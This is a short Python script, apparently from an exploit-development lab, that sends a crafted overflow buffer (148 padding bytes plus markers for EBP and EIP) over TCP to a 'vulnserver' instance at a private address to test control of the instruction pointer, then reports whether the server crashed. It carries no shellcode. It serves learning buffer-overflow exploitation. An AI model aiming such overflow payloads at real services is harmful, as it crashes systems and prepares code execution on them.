#!/usr/bin/python3
import socket

TARGET_IP   = '10.10.4.64'  # Your vulnserver IP
TARGET_PORT = 9999          # Your vulnserver Port

# FULL EIP OVERWRITE: 148 padding + BBBB (EBP) + BBBB (EIP)
payload = b"A" * 148 + b"BBBB" + b"BBBB"  

print("=== FINAL EIP CONTROL TEST ===")
print(f"Sending: 148 A's + BBBB(EBP) + BBBB(EIP)")
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(5)
s.connect((TARGET_IP, TARGET_PORT))
s.send(payload)
try:
    s.recv(1024)
    print("No crash - Offset wrong")
except:
    print("SERVER CRASHED - CHECK EIP!")
s.close()
